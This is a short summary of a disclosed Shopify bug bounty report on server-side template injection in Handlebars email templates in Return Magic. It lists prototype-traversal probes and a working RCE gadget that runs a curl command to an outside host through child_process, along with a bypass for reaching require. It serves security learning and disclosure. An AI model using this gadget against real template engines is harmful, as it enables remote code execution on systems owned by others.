# Shopify: Handlebars (Node) SSTI in Return Magic email templates ($10,000)

- **Vuln type / sub-variant:** SSTI in a Node.js/Handlebars email-template editor; prototype traversal -> RCE.
- **Target type:** Return Magic workflow email template editor; "Send me a test email" = observable render channel.
- **Recon signal:** `{{this}}` -> `[Object Object]`; `{{this.__proto__.constructor.name}}` -> `Object` -> Node.js/Handlebars. (`{{7*7}}` does NOT evaluate in Handlebars - arithmetic isn't the probe here.)
- **Root cause:** user-supplied Handlebars templates allow helper-function abuse + prototype traversal to reach Node internals.
- **Exploitation steps:**
  1. `{{this}}`/`{{this.__proto__}}`/`{{this.__proto__.constructor.name}}` to prove Node + traverse the prototype chain.
  2. RCE via module constructor (global.require undefined): `process.mainModule.constructor._load('child_process').exec('curl http://[ip]:[port]/')`.
  3. Deliver a test email to observe execution.
- **Bypasses used:** reach `require` through `process.mainModule.constructor._load` when `require`/`global.require` is unavailable.
- **Impact:** RCE. Bounty $10,000 (reduced: Return Magic has limited merchant data).
- **Bounty:** $10,000. Fix: switched handlebars.js -> mustache.js (logic-less).
- **Lesson / pattern:** Node/Handlebars SSTI detects via `{{this.__proto__.constructor.name}}`, not `{{7*7}}`; RCE gadget `process.mainModule.constructor._load('child_process')`. Even an "almost-bug" showing `[Object Object]` is worth pushing. Mustache (logic-less) is the fix.
- **Source:**
  - Title: H1-514 SSTI in Return Magic email templates
  - Author: zombiehelp54 (Mahmoud G.)
  - URL: https://hackerone.com/reports/423541
  - Date: 2018-10-13 (disclosed 2019-04-04)
  - Disclosed report: https://hackerone.com/reports/423541
  - Raw file: `sources/ssti/20-h1-shopify-handlebars-rce.md`
